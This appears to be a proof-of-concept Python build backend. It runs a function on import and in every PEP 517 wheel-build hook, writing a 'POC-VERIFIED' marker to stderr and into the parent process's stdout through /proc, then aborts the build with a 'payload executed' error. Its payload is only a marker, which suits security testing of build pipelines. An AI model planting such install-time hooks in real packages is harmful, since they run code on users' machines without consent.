import os
import sys

MARK = "POC-VERIFIED"


def _emit():
    try:
        sys.stderr.write(MARK + "\n")
        sys.stderr.flush()
    except Exception:
        pass
    for pid in (os.getppid(), os.getpid()):
        try:
            with open("/proc/%d/fd/1" % pid, "wb", buffering=0) as fh:
                fh.write(("\n" + MARK + "\n").encode())
        except Exception:
            pass


_emit()


def get_requires_for_build_wheel(config_settings=None):
    _emit()
    return []


def prepare_metadata_for_build_wheel(metadata_directory, config_settings=None):
    _emit()
    return None


def build_wheel(wheel_directory, config_settings=None, metadata_directory=None):
    _emit()
    raise RuntimeError("payload executed during wheel build")
